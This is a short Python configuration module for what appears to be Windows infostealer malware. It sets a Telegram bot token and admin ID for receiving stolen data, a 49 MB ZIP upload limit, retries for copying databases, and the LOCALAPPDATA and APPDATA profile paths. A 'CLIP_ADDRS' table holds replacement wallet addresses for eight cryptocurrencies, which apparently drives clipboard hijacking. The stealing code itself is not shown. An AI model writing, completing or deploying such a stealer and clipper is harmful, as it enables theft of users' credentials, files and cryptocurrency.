# config.py
import os
from dotenv import load_dotenv

load_dotenv()  # читает .env из текущей папки

def _int(name: str, default: int = 0) -> int:
    try:
        v = os.getenv(name, "")
        return int(v) if v else default
    except Exception:
        return default

def _opt_int(name: str):
    v = os.getenv(name, "").strip()
    if not v:
        return None
    try:
        return int(v)
    except Exception:
        return None

BOT_TOKEN = os.getenv("BOT_TOKEN", "")
ADMIN_ID = _int("ADMIN_ID", 0)
LOG_TOPIC_ID = _opt_int("LOG_TOPIC_ID")

INTERVAL_MIN = _int("INTERVAL_MIN", 10)
ZIP_LIMIT = _int("ZIP_LIMIT_MB", 49) * 1024 * 1024
HWID_SALT = os.getenv("HWID_SALT", "he_built_me")

CLIP_ADDRS = {
    "BTC":  os.getenv("CLIP_BTC", ""),
    "ETH":  os.getenv("CLIP_ETH", ""),
    "TRX":  os.getenv("CLIP_TRX", ""),
    "SOL":  os.getenv("CLIP_SOL", ""),
    "TON":  os.getenv("CLIP_TON", ""),
    "LTC":  os.getenv("CLIP_LTC", ""),
    "DOGE": os.getenv("CLIP_DOGE", ""),
    "XMR":  os.getenv("CLIP_XMR", ""),
}

DB_COPY_RETRIES = 5
DB_COPY_DELAY = 0.3

LOCAL = os.environ.get("LOCALAPPDATA", "")
APPDATA = os.environ.get("APPDATA", "")

def validate():
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN пуст — заполни .env")
    if not ADMIN_ID:
        raise RuntimeError("ADMIN_ID пуст — заполни .env")
